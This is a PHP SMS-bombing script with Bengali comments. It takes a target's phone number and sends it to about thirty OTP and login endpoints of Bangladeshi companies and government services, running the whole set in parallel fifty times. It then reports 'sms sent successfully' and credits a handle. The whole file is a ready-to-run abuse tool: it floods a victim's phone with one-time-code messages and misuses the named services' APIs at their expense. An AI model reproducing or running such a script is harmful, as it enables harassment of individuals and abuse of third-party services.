<?php
// ডাইনামিক নম্বর প্যারামিটার (CLI বা GET)
if (php_sapi_name() === 'cli') {
    $number = $argv[1] ?? null;
} else {
    $number = $_GET['number'] ?? null;
}

if (!$number) {
    if (php_sapi_name() === 'cli') {
        fwrite(STDERR, "Usage: php script.php <mobile_number>\n");
    } else {
        header('Content-Type: application/json');
        echo json_encode(["error" => "Mobile number is required"]);
    }
    exit(1);
}

// সব API (ডুপ্লিকেট বাদ দিয়ে, সম্পূর্ণ তালিকা)
$apis = [
    [
        "url" => "https://waltonplaza.com.bd/api/auth/otp/create",
        "data" => [
            "auth" => [
                "countryCode" => "880",
                "deviceUuid" => "ee757830-f639-12f0-9f4d-2f972746fhg",
                "phone" => ""
            ],
            "captchaToken" => "recapcha"
        ]
    ],
    [
        "url" => "https://api.apex4u.com/api/auth/login",
        "data" => ["phoneNumber" => ""]
    ],
    [
        "url" => "https://core.easy.com.bd/api/v1/forgot-password-otp",
        "data" => [
            "device_key" => "2ea97d276a980993308116baa292cec9",
            "mobile" => ""
        ]
    ],
    [
        "url" => "https://bikroy.com/data/phone_number_login/verifications/phone_login",
        "data" => ["phone" => ""]
    ],
    [
        "url" => "https://api.chardike.com/api/otp/send",
        "data" => ["phone" => "", "otp_type" => "login"]
    ],
    [
        "url" => "https://mybtcl.btcl.gov.bd/api/ecare/anonym/sendOTP.json",
        "data" => ["phoneNbr" => "", "OTPType" => 1.0, "userName" => "", "email" => ""]
    ],
    [
        "url" => "https://8t09wa0n0a.execute-api.ap-south-1.amazonaws.com/poc/api/v1/otp/send",
        "data" => ["phone" => ""]
    ],
    [
        "url" => "https://gateway.otithee.com/api/v1/generate-otp",
        "data" => ["request_type" => "registration", "mobile_number" => ""]
    ],
    [
        "url" => "https://developer.quizgiri.xyz/api/v2.0/send-otp",
        "data" => ["country_code" => "+88", "phone" => ""]
    ],
    [
        "url" => "https://new.mojaru.com/api/student/login",
        "data" => ["mobile_or_email" => ""]
    ],
    [
        "url" => "https://appcity.grameenphone.com/proxy/v2/user/session/get-otp",
        "data" => ["mobileNumber" => ""]
    ],
    [
        "url" => "https://api.garibookadmin.com/api/v3/user/login",
        "data" => ["recaptcha_token" => "garibookcaptcha", "mobile" => "", "channel" => "web"]
    ],
    [
        "url" => "https://api-dynamic.bioscopelive.com/v2/auth/login",
        "data" => ["number" => ""]
    ],
    [
        "url" => "https://www.bangladeshimatrimony.com/register/editmobileno.php?mobileNo=",
        "data" => []
    ],
    [
        "url" => "https://api.upaysystem.com/dfsc/oam/app/v1/wallet-verification-init/",
        "data" => [
            "wallet_number" => "",
            "geo_location" => ["lat" => 23.8979093, "long" => 89.1356346],
            "referral" => "",
            "firebase_token" => "e7XC0AWRR5C6rGMm6yCaZ8:APA91bHnbvs1bA_qXXb55W9GmsKmuzAUkgaR770HBH9hZCLjFV6HCejAsRGggvnD7c5dv2q_pOAdwY1peeTlzzn49cjPESTZ0NdR-bIhwe9_6of6rosH0AI",
            "device_uuid" => "c65m117a8cbf5b1851b29f8b",
            "mno" => "Robi"
        ]
    ],
    [
        "url" => "https://api-dynamic.chorki.com/v2/auth/login",
        "data" => ["number" => ""]
    ],
    [
        "url" => "https://api.deeptoplay.com/v2/auth/login",
        "data" => ["number" => ""]
    ],
    [
        "url" => "https://api.redx.com.bd/v1/merchant/registration/generate-registration-otp",
        "data" => ["phoneNumber" => ""]
    ],
    [
        "url" => "https://bb-api.bohubrihi.com/public/activity/otp",
        "data" => ["phone" => "", "intent" => "login"]
    ],
    [
        "url" => "https://backend.timezonebd.com/api/v1/user/otp-login",
        "data" => ["phone" => ""]
    ],
    [
        "url" => "https://bkshopthc.grameenphone.com/api/v1/fwa/request-for-otp",
        "data" => ["phone" => "", "language" => "en", "email" => ""]
    ],
    [
        "url" => "https://api.shikho.com/public/activity/otp",
        "data" => ["phone" => "", "intent" => "ap-discount-request"]
    ],
    [
        "url" => "https://edgecoursebd.com/register",
        "data" => ["phone" => ""]
    ],
    [
        "url" => "https://api.ghoorilearning.com/api/auth/signup/otp",
        "data" => ["mobile_no" => ""]
    ],
    [
        "url" => "https://api.ostad.app/api/v2/user/with-otp",
        "data" => ["msisdn" => ""]
    ],
    [
        "url" => "https://www.ieducationbd.com/api/account/check_user",
        "data" => ["mobile" => ""]
    ],
    [
        "url" => "https://apialpha.pbs.com.bd/api/OTP/generateOTP",
        "data" => ["userPhone" => "", "otp" => ""]
    ],
    [
        "url" => "https://www.shwapno.com/api/auth",
        "data" => ["phoneNumber" => ""]
    ],
    [
        "url" => "https://api.osudpotro.com/api/v1/users/send_otp",
        "data" => ["mobile" => "", "deviceToken" => "web", "language" => "en", "os" => "web"]
    ]
];

// নম্বর বসানোর ফাংশন
function prepareRequests($apis, $number) {
    $requests = [];
    foreach ($apis as $api) {
        $url = $api['url'];
        $data = $api['data'];
        
        switch ($url) {
            case "https://waltonplaza.com.bd/api/auth/otp/create":
                $data['auth']['phone'] = $number;
                break;
            case "https://api.apex4u.com/api/auth/login":
                $data['phoneNumber'] = $number;
                break;
            case "https://core.easy.com.bd/api/v1/forgot-password-otp":
                $data['mobile'] = $number;
                break;
            case "https://bikroy.com/data/phone_number_login/verifications/phone_login":
                $data['phone'] = $number;
                break;
            case "https://api.chardike.com/api/otp/send":
                $data['phone'] = $number;
                break;
            case "https://mybtcl.btcl.gov.bd/api/ecare/anonym/sendOTP.json":
                $data['phoneNbr'] = $number;
                break;
            case "https://8t09wa0n0a.execute-api.ap-south-1.amazonaws.com/poc/api/v1/otp/send":
                $data['phone'] = $number;
                break;
            case "https://gateway.otithee.com/api/v1/generate-otp":
                $data['mobile_number'] = $number;
                break;
            case "https://developer.quizgiri.xyz/api/v2.0/send-otp":
                $data['phone'] = $number;
                break;
            case "https://new.mojaru.com/api/student/login":
                $data['mobile_or_email'] = $number;
                break;
            case "https://appcity.grameenphone.com/proxy/v2/user/session/get-otp":
                $data['mobileNumber'] = $number;
                break;
            case "https://api.garibookadmin.com/api/v3/user/login":
                $data['mobile'] = $number;
                break;
            case "https://api-dynamic.bioscopelive.com/v2/auth/login":
                $data['number'] = $number;
                break;
            case "https://www.bangladeshimatrimony.com/register/editmobileno.php?mobileNo=":
                $url .= $number;
                $data = [];
                break;
            case "https://api.upaysystem.com/dfsc/oam/app/v1/wallet-verification-init/":
                $data['wallet_number'] = $number;
                break;
            case "https://api-dynamic.chorki.com/v2/auth/login":
                $data['number'] = $number;
                break;
            case "https://api.deeptoplay.com/v2/auth/login":
                $data['number'] = $number;
                break;
            case "https://api.redx.com.bd/v1/merchant/registration/generate-registration-otp":
                $data['phoneNumber'] = $number;
                break;
            case "https://bb-api.bohubrihi.com/public/activity/otp":
                $data['phone'] = $number;
                break;
            case "https://backend.timezonebd.com/api/v1/user/otp-login":
                $data['phone'] = $number;
                break;
            case "https://bkshopthc.grameenphone.com/api/v1/fwa/request-for-otp":
                $data['phone'] = $number;
                break;
            case "https://api.shikho.com/public/activity/otp":
                $data['phone'] = $number;
                break;
            case "https://edgecoursebd.com/register":
                $data['phone'] = $number;
                break;
            case "https://api.ghoorilearning.com/api/auth/signup/otp":
                $data['mobile_no'] = $number;
                break;
            case "https://api.ostad.app/api/v2/user/with-otp":
                $data['msisdn'] = $number;
                break;
            case "https://www.ieducationbd.com/api/account/check_user":
                $data['mobile'] = $number;
                break;
            case "https://apialpha.pbs.com.bd/api/OTP/generateOTP":
                $data['userPhone'] = $number;
                break;
            case "https://www.shwapno.com/api/auth":
                $data['phoneNumber'] = $number;
                break;
            case "https://api.osudpotro.com/api/v1/users/send_otp":
                $data['mobile'] = $number;
                break;
        }
        
        $requests[] = ['url' => $url, 'data' => $data];
    }
    return $requests;
}

// দ্রুত সমান্তরাল কল (টাইমআউট ৩ সেকেন্ড)
function executeParallelRequests($requests) {
    $mh = curl_multi_init();
    $handles = [];
    foreach ($requests as $idx => $req) {
        $ch = curl_init();
        curl_setopt($ch, CURLOPT_URL, $req['url']);
        curl_setopt($ch, CURLOPT_RETURNTRANSFER, true);
        curl_setopt($ch, CURLOPT_POST, true);
        curl_setopt($ch, CURLOPT_POSTFIELDS, json_encode($req['data']));
        curl_setopt($ch, CURLOPT_HTTPHEADER, ['Content-Type: application/json']);
        curl_setopt($ch, CURLOPT_TIMEOUT, 3);
        curl_multi_add_handle($mh, $ch);
        $handles[$idx] = $ch;
    }
    
    $running = null;
    do {
        curl_multi_exec($mh, $running);
        curl_multi_select($mh);
    } while ($running > 0);
    
    foreach ($handles as $ch) {
        curl_multi_remove_handle($mh, $ch);
        curl_close($ch);
    }
    curl_multi_close($mh);
}

// ৫০ বার লুপ
for ($i = 0; $i < 50; $i++) {
    $requests = prepareRequests($apis, $number);
    executeParallelRequests($requests);
}

// শুধু JSON আউটপুট এবং ক্রেডিট
if (php_sapi_name() !== 'cli') {
    header('Content-Type: application/json');
}
echo json_encode(["status" => "sms sent successfully"]);
echo "\napi onwer @CYBER_X_OF_BANGLADESHS\n";
?>